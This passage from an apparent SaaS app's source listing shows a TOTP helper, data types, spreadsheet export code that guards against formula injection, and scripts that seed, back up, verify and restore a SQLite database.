  for (const ch of secret.replace(/[\s=]/g, "").toUpperCase()) {
    const i = ALPHABET.indexOf(ch);
    if (i < 0) throw new Error("bad secret");
    bits += i.toString(2).padStart(5, "0");
  }
  return Buffer.from((bits.match(/.{8}/g) ?? []).map((b) => parseInt(b, 2)));
}

export function totpAt(secret: string, step: number): string {
  const msg = Buffer.alloc(8);
  msg.writeBigUInt64BE(BigInt(step));
  const h = crypto.createHmac("sha1", decode(secret)).update(msg).digest();
  const o = h[h.length - 1] & 15;
  return ((h.readUInt32BE(o) & 0x7fffffff) % 1_000_000).toString().padStart(6, "0");
}

/**
 * Checks a code against the current 30-second step and one step either side (clock drift).
 * Returns the matching step, or null. Steps at or before `lastUsedStep` are refused, so a code
 * that was already used (for example read over someone's shoulder) cannot be replayed.
 */
export function verifyTotp(secret: string, code: string, lastUsedStep: number | null, now = Date.now()): number | null {
  const clean = code.replace(/\s/g, "");
  if (!/^\d{6}$/.test(clean)) return null;
  const current = Math.floor(now / 1000 / TOTP_STEP_SECONDS);
  for (const step of [current - 1, current, current + 1]) {
    if (lastUsedStep != null && step <= lastUsedStep) continue;
    const expected = totpAt(secret, step);
    if (crypto.timingSafeEqual(Buffer.from(expected), Buffer.from(clean))) return step;
  }
  return null;
}

/** otpauth:// link that authenticator apps import (also what a QR code would encode). */
export function otpauthUri(secret: string, account: string, issuer: string) {
  const label = encodeURIComponent(`${issuer}:${account}`);
  return `otpauth://totp/${label}?secret=${secret}&issuer=${encodeURIComponent(issuer)}&algorithm=SHA1&digits=6&period=${TOTP_STEP_SECONDS}`;
}
```

### lib/types.ts

79 lines

```ts
import type { MetricCategory } from "./categories";

/** Stored enum. "yellow" is shown as "Amber" in the UI (see lib/status.ts); the value stays for compatibility. */
export type Status = "green" | "yellow" | "red";
export type MetricFormat = "percent" | "number" | "currency" | "picklist" | "boolean";
export type Comparator = "<" | "<=" | ">" | ">=" | "==" | "!=" | "between";

export interface Tenant {
  id: number; name: string; slug: string; status: "active" | "suspended";
  plan_tier: string; seat_limit: number; report_schedule: "daily" | "weekly" | "monthly";
  base_score: number; green_min: number; yellow_min: number;
  renewal_window_days: number; stale_days: number; created_at: string;
  /** days the company may stay suspended before its data is deleted; null = kept until deleted by hand */
  retention_days: number | null; suspended_at: string | null;
}

export interface User {
  id: number; tenant_id: number | null; email: string; name: string; password_hash: string;
  must_change_password?: number;
  mfa_secret?: string | null; mfa_enabled?: number; mfa_last_step?: number | null;
  is_super_admin: number; is_company_admin: number; role_id: number | null; bu_id: number | null;
  reports_to: number | null; status: "active" | "disabled"; created_at: string;
  designation: string | null; joining_date: string | null; date_of_birth: string | null;
  gender: string | null; country: string | null; avatar_url: string | null;
}

export interface Metric {
  id: number; tenant_id: number; name: string; kind: "quantitative" | "qualitative";
  format: MetricFormat; options_json: string; direction: "higher" | "lower";
  editable_by: "admin" | "csm"; description: string; sort_order: number;
  /** Adoption, Operational, ... (see lib/categories.ts) */
  category: MetricCategory;
}

export interface Account {
  id: number; tenant_id: number; name: string; owner_id: number | null; bu_id: number | null;
  renewal_date: string | null; score: number | null; status: Status | null;
  explain_json: string | null; scored_at: string | null; created_at: string; updated_at: string;
  /** customer hierarchy: NULL = top-level (standalone or Parent); else Child of that account (same tenant) */
  parent_account_id: number | null; child_dimension_type: string | null; child_segment_label: string | null;
}

export type ConditionNode =
  | { type: "group"; op: "AND" | "OR"; children: ConditionNode[] }
  | { type: "cond"; metricId: number; cmp: Comparator; value: string; value2?: string };

export interface Rule {
  id: number; tenant_id: number; name: string; condition_json: string; points: number;
  flag: "none" | "yellow" | "red"; active: number; sort_order: number;
  /** what the account owner should do when this rule fires (shown in explanations, the Digest and alerts) */
  recommendation: string;
  /** 1 = an alert is opened while this rule fires */
  raise_alert: number;
  /** metric = condition on metric values (adds points); score_drop = trend alert, no points, no condition */
  kind: "metric" | "score_drop";
  /** score_drop only: alert when the health score falls by at least drop_points within lookback_days */
  drop_points: number | null; lookback_days: number | null;
}

/** A score-drop rule that is met: the score fell by `drop` points within `days` days (from the highest score then). */
export interface TrendAlert {
  ruleId: number; name: string; flag: "none" | "yellow" | "red"; drop: number; from: number; to: number; days: number; recommendation?: string;
}

export interface FiredRule {
  ruleId: number; name: string; points: number; flag: "none" | "yellow" | "red"; reason: string;
  /** recommended action at scoring time (older explanations have none) */
  recommendation?: string;
  /** category of the metrics in the rule's condition, at scoring time (older explanations have none) */
  category?: MetricCategory;
}
export interface Explain {
  base: number; fired: FiredRule[]; rawScore: number; score: number;
  thresholdStatus: Status; flagStatus: Status | null; status: Status; computedAt: string;
  /** score-drop rules that are met (no points; their flag can worsen the status like any rule flag) */
  trend?: TrendAlert[];
}

export type ActionResult = { ok?: string; error?: string } | null;
```

### lib/xlsx-server.ts

36 lines

```ts
import "server-only";
import * as XLSX from "@e965/xlsx";
import { csvSafe, excelSafe } from "./text-input";
import { todayIn } from "./dates";

export function xlsxResponse(sheets: Record<string, Record<string, unknown>[] | unknown[][]>, filename: string, headersFor?: Record<string, string[]>) {
  const wb = XLSX.utils.book_new();
  for (const [name, rows] of Object.entries(sheets)) {
    let ws: XLSX.WorkSheet;
    // H4: a cell over Excel's 32,767-character limit would make the whole export fail: shorten it
    if (rows.length && Array.isArray(rows[0])) ws = XLSX.utils.aoa_to_sheet((rows as unknown[][]).map((r) => r.map(excelSafe)));
    else if (rows.length) ws = XLSX.utils.json_to_sheet((rows as Record<string, unknown>[]).map((r) => Object.fromEntries(Object.entries(r).map(([k, v]) => [k, excelSafe(v)]))));
    else ws = XLSX.utils.aoa_to_sheet([headersFor?.[name] ?? ["(no rows)"]]);
    XLSX.utils.book_append_sheet(wb, ws, name.slice(0, 31));
  }
  const buf = XLSX.write(wb, { type: "buffer", bookType: "xlsx" }) as Buffer;
  return new Response(new Uint8Array(buf), {
    headers: {
      "Content-Type": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
      "Content-Disposition": `attachment; filename="${filename}"`,
    },
  });
}

export function csvResponse(rows: Record<string, unknown>[], filename: string) {
  // CSV has no cell types: neutralise text that a spreadsheet would run as a formula (H3)
  const safeRows = rows.map((r) => Object.fromEntries(Object.entries(r).map(([k, v]) => [csvSafe(k), csvSafe(v)])));
  const ws = XLSX.utils.json_to_sheet(safeRows);
  const csv = XLSX.utils.sheet_to_csv(ws);
  return new Response("﻿" + csv, {
    headers: { "Content-Type": "text/csv; charset=utf-8", "Content-Disposition": `attachment; filename="${filename}"` },
  });
}

export const stamp = () => todayIn();
export const safe = (s: string) => s.replace(/[^a-z0-9-]+/gi, "-").replace(/^-|-$/g, "").toLowerCase();
```

## Part 5: scripts/

### scripts/init-db.mjs

48 lines

```js
// Initializes the local SQLite database and seeds ONLY the Platform Super Admin.
// Usage: npm run db:init   |   npm run db:reset (deletes the DB first)
import Database from "better-sqlite3";
import bcrypt from "bcryptjs";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";

const DB_PATH = process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db");
const EMAIL = "superadmin@platform.io";
// No built-in default: SUPERADMIN_PASSWORD, or a one-time password printed once. Changed at first sign-in.
const PASSWORD = process.env.SUPERADMIN_PASSWORD || "Init-" + crypto.randomBytes(9).toString("base64url") + "7!";

if (process.argv.includes("--reset")) {
  for (const f of [DB_PATH, DB_PATH + "-wal", DB_PATH + "-shm"]) if (fs.existsSync(f)) fs.rmSync(f);
  console.log("Deleted existing database.");
}
fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
const db = new Database(DB_PATH);
db.pragma("journal_mode = WAL");
db.exec(fs.readFileSync(path.join(process.cwd(), "lib", "schema.sql"), "utf8"));
// additive migration: sliding-session column (older DBs); old long-lived sessions are dropped
if (!db.prepare("PRAGMA table_info(sessions)").all().some((c) => c.name === "last_activity")) {
  db.exec("ALTER TABLE sessions ADD COLUMN last_activity TEXT");
  db.exec("DELETE FROM sessions");
}
// additive migrations (mirror lib/db.ts): user profile fields, business-unit hierarchy + metadata
const addColumns = (table, defs) => {
  const have = new Set(db.prepare(`PRAGMA table_info(${table})`).all().map((c) => c.name));
  for (const [col, def] of Object.entries(defs)) if (!have.has(col)) db.exec(`ALTER TABLE ${table} ADD COLUMN ${col} ${def}`);
};
addColumns("users", { must_change_password: "INTEGER NOT NULL DEFAULT 0", designation: "TEXT", joining_date: "TEXT", date_of_birth: "TEXT", gender: "TEXT", country: "TEXT", avatar_url: "TEXT" });
addColumns("business_units", { parent_bu_id: "INTEGER REFERENCES business_units(id) ON DELETE SET NULL", country: "TEXT", industry_sector: "TEXT" });
db.exec("CREATE INDEX IF NOT EXISTS idx_bu_parent ON business_units(parent_bu_id)");
db.prepare("INSERT OR IGNORE INTO platform_settings (id) VALUES (1)").run();
const sa = db.prepare("SELECT email FROM users WHERE is_super_admin = 1 LIMIT 1").get();
if (!sa) {
  db.prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_super_admin, must_change_password) VALUES (NULL, ?, ?, ?, 1, 1)")
    .run(EMAIL, "Platform Super Admin", bcrypt.hashSync(PASSWORD, 10));
  console.log(process.env.SUPERADMIN_PASSWORD
    ? `Seeded Platform Super Admin: ${EMAIL} (password from SUPERADMIN_PASSWORD)`
    : `Seeded Platform Super Admin: ${EMAIL} / one-time password (shown once): ${PASSWORD}`);
  console.log("A new password is required at first sign-in.");
} else {
  console.log(`Platform Super Admin already exists: ${sa.email}`);
}
console.log(`Database ready at ${DB_PATH}`);
db.close();
```

### scripts/seed-demo.mjs

151 lines

```js
// Seeds a clean, realistic DEMO tenant for the product video (or a sales demo).
// - Company A "Northstar Cloud": CEO -> VP of Customer Success -> Director -> 2 CSMs (+ a RevOps company admin)
// - Custom metric registry + active IF / AND / OR churn-risk rules (no accounts: those come from the Excel upload)
// - Company B "Helix Robotics" (empty) to demonstrate tenant isolation
// - Writes demo-accounts-upload.xlsx (8 B2B accounts) to the project root
// Idempotent: re-running deletes and recreates both demo tenants. Never touches other tenants.
// Usage: node scripts/seed-demo.mjs
import Database from "better-sqlite3";
import bcrypt from "bcryptjs";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import * as XLSX from "@e965/xlsx";

const ROOT = process.cwd();
const DB_PATH = process.env.RETENTIA_DB_PATH || path.join(ROOT, "data", "retentia.db");
const SA_EMAIL = "superadmin@platform.io";
// No built-in passwords: take them from the environment, otherwise generate one-time passwords and print
// them once. Every seeded account must choose its own password at first sign-in.
const oneTime = () => "Demo-" + crypto.randomBytes(9).toString("base64url") + "7!";
const SA_PASSWORD = process.env.SUPERADMIN_PASSWORD || oneTime();
const USER_PASSWORD = process.env.DEMO_PASSWORD || oneTime();
const COMPANY_A = "Northstar Cloud";
const COMPANY_B = "Helix Robotics";

fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
const db = new Database(DB_PATH);
db.pragma("journal_mode = WAL");
db.pragma("foreign_keys = ON");
db.exec(fs.readFileSync(path.join(ROOT, "lib", "schema.sql"), "utf8"));
if (!db.prepare("PRAGMA table_info(users)").all().some((c) => c.name === "must_change_password"))
  db.exec("ALTER TABLE users ADD COLUMN must_change_password INTEGER NOT NULL DEFAULT 0");
db.prepare("INSERT OR IGNORE INTO platform_settings (id) VALUES (1)").run();

// Platform Super Admin (created if missing; password reset only when DEMO_RESET_SUPERADMIN=1)
const sa = db.prepare("SELECT id FROM users WHERE is_super_admin = 1 LIMIT 1").get();
if (!sa) {
  db.prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_super_admin, must_change_password) VALUES (NULL, ?, ?, ?, 1, 1)")
    .run(SA_EMAIL, "Platform Super Admin", bcrypt.hashSync(SA_PASSWORD, 10));
} else if (process.env.DEMO_RESET_SUPERADMIN === "1") {
  db.prepare("UPDATE users SET email = ?, password_hash = ?, status = 'active', must_change_password = 1 WHERE id = ?").run(SA_EMAIL, bcrypt.hashSync(SA_PASSWORD, 10), sa.id);
}

const pw = bcrypt.hashSync(USER_PASSWORD, 10);
const DEMO_EMAIL_DOMAINS = ["northstar.demo", "helix.demo"];

const seed = db.transaction(() => {
  // wipe previous demo data
  for (const name of [COMPANY_A, COMPANY_B]) {
    const t = db.prepare("SELECT id FROM tenants WHERE name = ?").get(name);
    if (t) {
      db.prepare("DELETE FROM sessions WHERE user_id IN (SELECT id FROM users WHERE tenant_id = ?)").run(t.id);
      db.prepare("DELETE FROM audit_log WHERE tenant_id = ?").run(t.id);
      db.prepare("DELETE FROM tenants WHERE id = ?").run(t.id);
    }
  }
  for (const d of DEMO_EMAIL_DOMAINS) db.prepare("DELETE FROM users WHERE email LIKE ? AND is_super_admin = 0").run(`%@${d}`);
  db.prepare("DELETE FROM sessions WHERE user_id IN (SELECT id FROM users WHERE is_super_admin = 1)").run();
  db.prepare("UPDATE sessions SET impersonate_tenant_id = NULL").run();

  const mkTenant = (name, slug, plan, seats) =>
    Number(db.prepare("INSERT INTO tenants (name, slug, plan_tier, seat_limit, report_schedule) VALUES (?, ?, ?, ?, 'weekly')").run(name, slug + "-" + Date.now().toString(36), plan, seats).lastInsertRowid);

  // ---------------- Company A ----------------
  const A = mkTenant(COMPANY_A, "northstar-cloud", "Growth", 25);
  const role = (n) => Number(db.prepare("INSERT INTO roles (tenant_id, name) VALUES (?, ?)").run(A, n).lastInsertRowid);
  const R = { ceo: role("CEO"), vp: role("VP of Customer Success"), dir: role("Director"), csm: role("CSM"), ops: role("RevOps Admin") };
  const bu = (n) => Number(db.prepare("INSERT INTO business_units (tenant_id, name) VALUES (?, ?)").run(A, n).lastInsertRowid);
  const BU = { ent: bu("Enterprise"), mm: bu("Mid-Market") };
  const user = (name, email, roleId, buId, mgr, admin = 0) =>
    Number(db.prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_company_admin, role_id, bu_id, reports_to, must_change_password) VALUES (?,?,?,?,?,?,?,?,1)")
      .run(A, email, name, pw, admin, roleId, buId, mgr).lastInsertRowid);
  const ceo = user("Maya Chen", "maya.chen@northstar.demo", R.ceo, null, null);
  const vp = user("Daniel Brooks", "daniel.brooks@northstar.demo", R.vp, null, ceo);
  const dir = user("Priya Nair", "priya.nair@northstar.demo", R.dir, BU.ent, vp);
  user("Jordan Lee", "jordan.lee@northstar.demo", R.csm, BU.ent, dir);
  user("Sofia Martinez", "sofia.martinez@northstar.demo", R.csm, BU.mm, dir);
  user("Alex Rivera", "alex.rivera@northstar.demo", R.ops, null, ceo, 1);

  const metric = (name, kind, format, direction, editable, options, description, order) =>
    Number(db.prepare("INSERT INTO metrics (tenant_id, name, kind, format, options_json, direction, editable_by, description, sort_order) VALUES (?,?,?,?,?,?,?,?,?)")
      .run(A, name, kind, format, JSON.stringify(options), direction, editable, description, order).lastInsertRowid);
  const M = {
    arr: metric("ARR", "quantitative", "currency", "higher", "admin", [], "Annual recurring revenue under contract.", 0),
    adopt: metric("Product Adoption", "quantitative", "percent", "higher", "admin", [], "Share of licensed seats active in the last 30 days.", 1),
    attr: metric("Client Attrition Risk", "quantitative", "percent", "lower", "admin", [], "Modelled probability of logo or seat churn at renewal.", 2),
    sent: metric("Executive Sponsor Sentiment", "qualitative", "picklist", "higher", "csm", ["Champion", "Supportive", "Neutral", "Concerned", "Detractor"], "CSM read-out after the last executive touchpoint.", 3),
    days: metric("Days to Renewal", "quantitative", "number", "higher", "admin", [], "Calendar days until the contract renews.", 4),
    esc: metric("Open Escalations", "quantitative", "number", "lower", "admin", [], "Open P1/P2 tickets or executive complaints.", 5),
  };
  // health driver categories (column exists on databases created from lib/schema.sql since 2026-12-17)
  if (db.prepare("PRAGMA table_info(metrics)").all().some((x) => x.name === "category")) {
    const cat = db.prepare("UPDATE metrics SET category = ? WHERE id = ?");
    [[M.arr, "commercial"], [M.adopt, "adoption"], [M.attr, "commercial"], [M.sent, "sentiment"], [M.days, "commercial"], [M.esc, "operational"]].forEach(([id, c]) => cat.run(c, id));
  }
  const c = (metricId, cmp, value) => ({ type: "cond", metricId, cmp, value });
  const g = (op, ...children) => ({ type: "group", op, children });
  const rules = [
    ["Churn risk: attrition spike with weak adoption or a cold sponsor", g("AND", c(M.attr, ">", "15"), g("OR", c(M.adopt, "<", "40"), c(M.sent, "==", "Concerned"), c(M.sent, "==", "Detractor"))), -35, "red"],
    ["Renewal crunch: renewing within 90 days on weak adoption", g("AND", c(M.days, "<=", "90"), c(M.adopt, "<", "50")), -25, "yellow"],
    ["Executive sponsor has gone cold", g("OR", c(M.sent, "==", "Concerned"), c(M.sent, "==", "Detractor")), -20, "yellow"],
    ["Low product adoption", g("AND", c(M.adopt, "<", "40")), -15, "none"],
    ["High-value account under-adopted", g("AND", c(M.arr, ">=", "250000"), c(M.adopt, "<", "50")), -10, "yellow"],
    ["Multiple open escalations", g("AND", c(M.esc, ">=", "2")), -10, "none"],
  ];
  rules.forEach(([name, cond, pts, flag], i) =>
    db.prepare("INSERT INTO rules (tenant_id, name, condition_json, points, flag, sort_order) VALUES (?,?,?,?,?,?)").run(A, name, JSON.stringify(cond), pts, flag, i));

  // ---------------- Company B (isolation) ----------------
  const B = mkTenant(COMPANY_B, "helix-robotics", "Starter", 10);
  db.prepare("INSERT INTO users (tenant_id, email, name, password_hash, is_company_admin, must_change_password) VALUES (?,?,?,?,1,1)").run(B, "admin@helix.demo", "Helix Admin", pw);
  db.prepare("INSERT INTO metrics (tenant_id, name, kind, format, options_json, direction, editable_by, sort_order) VALUES (?, 'Adoption', 'quantitative', 'percent', '[]', 'higher', 'admin', 0)").run(B);
  return A;
});
const tenantA = seed();
db.close();

// ---------------- Excel upload file ----------------
const day = (n) => { const d = new Date(); d.setUTCHours(0, 0, 0, 0); d.setUTCDate(d.getUTCDate() + n); return d; };
const accounts = [
  // name, owner, unit, ARR, adoption, attrition, sentiment, days to renewal, escalations
  ["Vertex Freight Systems", "jordan.lee@northstar.demo", "Enterprise", 420000, 0.34, 0.22, "Concerned", 58, 3],
  ["Halcyon Health Partners", "jordan.lee@northstar.demo", "Enterprise", 310000, 0.71, 0.06, "Champion", 210, 0],
  ["Quantica Labs", "sofia.martinez@northstar.demo", "Mid-Market", 96000, 0.46, 0.12, "Neutral", 75, 1],
  ["Brightline Retail Group", "sofia.martinez@northstar.demo", "Enterprise", 265000, 0.38, 0.18, "Detractor", 40, 2],
  ["Nimbus Payroll", "sofia.martinez@northstar.demo", "Mid-Market", 54000, 0.82, 0.03, "Supportive", 300, 0],
  ["Copperleaf Insurance", "jordan.lee@northstar.demo", "Enterprise", 188000, 0.57, 0.09, "Supportive", 120, 1],
  ["Orchid Biosciences", "jordan.lee@northstar.demo", "Mid-Market", 72000, 0.36, 0.11, "Concerned", 160, 0],
  ["Summit Field Services", "sofia.martinez@northstar.demo", "Mid-Market", 130000, 0.64, 0.07, "Champion", 25, 0],
];
const header = ["Account Name", "Account Owner", "Business Unit", "Renewal Date", "ARR", "Product Adoption", "Client Attrition Risk", "Executive Sponsor Sentiment", "Days to Renewal", "Open Escalations"];
const aoa = [header, ...accounts.map(([n, o, u, arr, ad, at, s, d, e]) => [n, o, u, day(d), arr, ad, at, s, d, e])];
const ws = XLSX.utils.aoa_to_sheet(aoa, { cellDates: true });
for (let r = 2; r <= accounts.length + 1; r++) {
  ws[`D${r}`].z = "yyyy-mm-dd";
  ws[`E${r}`].z = "$#,##0";
  ws[`F${r}`].z = "0%";
  ws[`G${r}`].z = "0%";
}
ws["!cols"] = header.map((h) => ({ wch: Math.max(14, h.length + 2) }));
const wb = XLSX.utils.book_new();
XLSX.utils.book_append_sheet(wb, ws, "Accounts");
const out = path.join(ROOT, "demo-accounts-upload.xlsx");
fs.writeFileSync(out, XLSX.write(wb, { type: "buffer", bookType: "xlsx" }));

console.log(`Demo tenant "${COMPANY_A}" (id ${tenantA}) seeded: CEO -> VP of Customer Success -> Director -> 2 CSMs, 6 metrics, 6 rules.`);
console.log(`Isolation tenant "${COMPANY_B}" seeded.`);
console.log(process.env.DEMO_PASSWORD ? "Demo users use DEMO_PASSWORD." : `One-time demo user password (shown once): ${USER_PASSWORD}`);
if (!sa && !process.env.SUPERADMIN_PASSWORD) console.log(`One-time Super Admin password (shown once): ${SA_PASSWORD}`);
console.log("Every seeded account must choose its own password at first sign-in.");
console.log(`Wrote ${out} (${accounts.length} accounts).`);
```

### scripts/backup.mjs

102 lines

```js
// Backup of the Retentia database and uploaded files (H1). Safe to run while the app is running:
// it uses SQLite's online backup, so the copy is consistent even during imports.
//
//   node scripts/backup.mjs
//
// Each run writes data/backups/backup-<IST time>/ with:
//   retentia.db     consistent copy of the database (checked with PRAGMA integrity_check)
//   uploads/        copy of uploaded files (profile photos)
//   manifest.json   row counts, SHA-256 of every file, the git commit it was taken at
// Environment:
//   RETENTIA_DB_PATH          database to back up (default data/retentia.db)
//   RETENTIA_BACKUP_DIR       where backups go (default data/backups)
//   RETENTIA_BACKUP_KEEP      how many backup-* folders to keep (default 30; older ones are deleted)
//   RETENTIA_BACKUP_COPY_TO   optional second location, e.g. a OneDrive / Google Drive synced folder or a
//                             network share, so a copy lives off this machine
// Exit code 0 = backup written and verified; anything else = failed (schedulers can alert on it).
import Database from "better-sqlite3";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { execFileSync } from "node:child_process";

const DB_PATH = path.resolve(process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db"));
const DATA_DIR = path.dirname(DB_PATH);
const OUT_DIR = path.resolve(process.env.RETENTIA_BACKUP_DIR || path.join(DATA_DIR, "backups"));
const KEEP = Math.max(1, Number(process.env.RETENTIA_BACKUP_KEEP || 30));
const COPY_TO = process.env.RETENTIA_BACKUP_COPY_TO ? path.resolve(process.env.RETENTIA_BACKUP_COPY_TO) : null;

const istStamp = () => {
  const p = Object.fromEntries(new Intl.DateTimeFormat("en-CA", { timeZone: "Asia/Kolkata", year: "numeric", month: "2-digit", day: "2-digit", hour: "2-digit", minute: "2-digit", second: "2-digit", hourCycle: "h23" })
    .formatToParts(new Date()).map((x) => [x.type, x.value]));
  return `${p.year}-${p.month}-${p.day}T${p.hour}-${p.minute}-${p.second}-IST`;
};
const sha256 = (f) => crypto.createHash("sha256").update(fs.readFileSync(f)).digest("hex");
const log = (msg) => {
  const line = `${new Date().toISOString()} ${msg}`;
  console.log(line);
  try { fs.mkdirSync(OUT_DIR, { recursive: true }); fs.appendFileSync(path.join(OUT_DIR, "backup.log"), line + "\n"); } catch { /* logging must not stop a backup */ }
};

export function tableCounts(file) {
  const d = new Database(file, { readonly: true, fileMustExist: true });
  try {
    const tables = d.prepare("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%' ORDER BY name").all().map((r) => r.name);
    return Object.fromEntries(tables.map((t) => [t, d.prepare(`SELECT COUNT(*) n FROM "${t}"`).get().n]));
  } finally { d.close(); }
}

function copyDir(from, to, files, rel = "") {
  if (!fs.existsSync(from)) return;
  fs.mkdirSync(to, { recursive: true });
  for (const e of fs.readdirSync(from, { withFileTypes: true })) {
    const a = path.join(from, e.name), b = path.join(to, e.name), r = path.posix.join(rel, e.name);
    if (e.isDirectory()) copyDir(a, b, files, r);
    else if (e.isFile()) { fs.copyFileSync(a, b); files[`uploads/${r}`] = sha256(b); }
  }
}

async function main() {
  if (!fs.existsSync(DB_PATH)) throw new Error(`database not found: ${DB_PATH}`);
  const name = `backup-${istStamp()}`;
  const dir = path.join(OUT_DIR, name);
  const tmp = dir + ".partial";
  fs.rmSync(tmp, { recursive: true, force: true });
  fs.mkdirSync(tmp, { recursive: true });
  const t0 = Date.now();

  // 1. consistent online copy of the database
  const src = new Database(DB_PATH, { readonly: true, fileMustExist: true });
  try { await src.backup(path.join(tmp, "retentia.db")); } finally { src.close(); }
  // 2. verify the copy before calling it a backup
  const check = new Database(path.join(tmp, "retentia.db"), { readonly: true });
  let integrity;
  try { integrity = check.pragma("integrity_check", { simple: true }); } finally { check.close(); }
  if (integrity !== "ok") throw new Error(`integrity check of the copy failed: ${integrity}`);
  // 3. uploaded files
  const files = { "retentia.db": sha256(path.join(tmp, "retentia.db")) };
  copyDir(path.join(DATA_DIR, "uploads"), path.join(tmp, "uploads"), files);
  // 4. manifest
  let commit = null;
  try { commit = execFileSync("git", ["rev-parse", "--short", "HEAD"], { cwd: path.dirname(path.dirname(DB_PATH)), encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim(); } catch { /* git is optional */ }
  const manifest = { createdAt: new Date().toISOString(), source: DB_PATH, integrity, commit, counts: tableCounts(path.join(tmp, "retentia.db")), files };
  fs.writeFileSync(path.join(tmp, "manifest.json"), JSON.stringify(manifest, null, 1));
  fs.renameSync(tmp, dir); // only complete, verified backups get a backup-* name

  // 5. optional second copy away from this machine
  if (COPY_TO) {
    fs.mkdirSync(COPY_TO, { recursive: true });
    fs.cpSync(dir, path.join(COPY_TO, name), { recursive: true });
  }
  // 6. rotation: keep the newest KEEP backups (only folders this script made)
  for (const where of [OUT_DIR, COPY_TO].filter(Boolean)) {
    const all = fs.readdirSync(where).filter((n) => /^backup-\d{4}-\d{2}-\d{2}T[\d-]+-IST$/.test(n)).sort();
    for (const old of all.slice(0, Math.max(0, all.length - KEEP))) fs.rmSync(path.join(where, old), { recursive: true, force: true });
  }
  const mb = (fs.statSync(path.join(dir, "retentia.db")).size / 1048576).toFixed(1);
  log(`OK ${name}: ${mb} MB database, ${Object.keys(files).length - 1} uploaded file(s), ${manifest.counts.accounts ?? 0} accounts, ${((Date.now() - t0) / 1000).toFixed(1)} s${COPY_TO ? `, copied to ${COPY_TO}` : ""}`);
  return dir;
}

main().then((dir) => { if (process.argv.includes("--print-path")) console.log(dir); })
  .catch((e) => { log(`FAILED: ${e.message}`); process.exit(1); });
```

### scripts/restore-test.mjs

60 lines

```js
// Proves a backup can actually be restored, without touching the live database (H1).
//
//   node scripts/restore-test.mjs                 checks the newest backup in data/backups
//   node scripts/restore-test.mjs <backup folder> checks that one
//
// It copies the backup to a temporary folder and checks: every file's SHA-256 matches the manifest,
// SQLite integrity and foreign keys are fine, every table has the row count recorded at backup time,
// and the core data can be read (companies, users with password hashes, accounts with scores).
// Exit code 0 = restorable. Run it after every backup, or at least weekly.
import Database from "better-sqlite3";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

const DB_PATH = path.resolve(process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db"));
const OUT_DIR = path.resolve(process.env.RETENTIA_BACKUP_DIR || path.join(path.dirname(DB_PATH), "backups"));
const sha256 = (f) => crypto.createHash("sha256").update(fs.readFileSync(f)).digest("hex");

function newest() {
  const all = fs.existsSync(OUT_DIR) ? fs.readdirSync(OUT_DIR).filter((n) => /^backup-.*-IST$/.test(n)).sort() : [];
  if (!all.length) throw new Error(`no backups in ${OUT_DIR}`);
  return path.join(OUT_DIR, all.at(-1));
}

const dir = path.resolve(process.argv[2] || newest());
const problems = [];
const work = fs.mkdtempSync(path.join(os.tmpdir(), "retentia-restore-test-"));
try {
  const manifest = JSON.parse(fs.readFileSync(path.join(dir, "manifest.json"), "utf8"));
  fs.cpSync(dir, work, { recursive: true });
  for (const [rel, hash] of Object.entries(manifest.files)) {
    const f = path.join(work, ...rel.split("/"));
    if (!fs.existsSync(f)) problems.push(`missing file ${rel}`);
    else if (sha256(f) !== hash) problems.push(`file changed or damaged: ${rel}`);
  }
  if (!problems.length) {
    const d = new Database(path.join(work, "retentia.db"), { readonly: true, fileMustExist: true });
    try {
      const integrity = d.pragma("integrity_check", { simple: true });
      if (integrity !== "ok") problems.push(`integrity check: ${integrity}`);
      const fk = d.pragma("foreign_key_check");
      if (fk.length) problems.push(`${fk.length} broken foreign key reference(s)`);
      for (const [t, n] of Object.entries(manifest.counts)) {
        const now = d.prepare(`SELECT COUNT(*) n FROM "${t}"`).get().n;
        if (now !== n) problems.push(`table ${t}: ${now} rows, manifest says ${n}`);
      }
      const sa = d.prepare("SELECT COUNT(*) n FROM users WHERE is_super_admin = 1 AND password_hash LIKE '$2%'").get().n;
      if (sa < 1) problems.push("no Super Admin with a password in the backup");
      d.prepare("SELECT t.name, COUNT(a.id) n, AVG(a.score) s FROM tenants t LEFT JOIN accounts a ON a.tenant_id = t.id GROUP BY t.id").all();
    } finally { d.close(); }
  }
  if (problems.length) { console.error(`RESTORE TEST FAILED for ${path.basename(dir)}:\n- ${problems.join("\n- ")}`); process.exitCode = 1; }
  else console.log(`RESTORE TEST OK for ${path.basename(dir)}: ${Object.keys(manifest.files).length} file(s) verified, ${manifest.counts.tenants ?? 0} companies, ${manifest.counts.users ?? 0} users, ${manifest.counts.accounts ?? 0} accounts`);
} catch (e) {
  console.error(`RESTORE TEST FAILED for ${path.basename(dir)}: ${e.message}`);
  process.exitCode = 1;
} finally {
  fs.rmSync(work, { recursive: true, force: true });
}
```

### scripts/restore.mjs

36 lines

```js
// Restores a backup made by scripts/backup.mjs over the current database (H1).
// STOP THE APP FIRST. The current database is kept as data/pre-restore-<time>.db so nothing is lost.
//
//   node scripts/restore.mjs <backup folder> --yes
//
// Without --yes it only says what it would do.
import Database from "better-sqlite3";
import fs from "node:fs";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";

const DB_PATH = path.resolve(process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db"));
const DATA_DIR = path.dirname(DB_PATH);
const from = process.argv[2] && path.resolve(process.argv[2]);
if (!from || !fs.existsSync(path.join(from, "manifest.json"))) { console.error("Usage: node scripts/restore.mjs <backup folder> --yes"); process.exit(2); }

// refuse to restore an unverified backup
execFileSync(process.execPath, [path.join(path.dirname(fileURLToPath(import.meta.url)), "restore-test.mjs"), from], { stdio: "inherit", env: process.env });

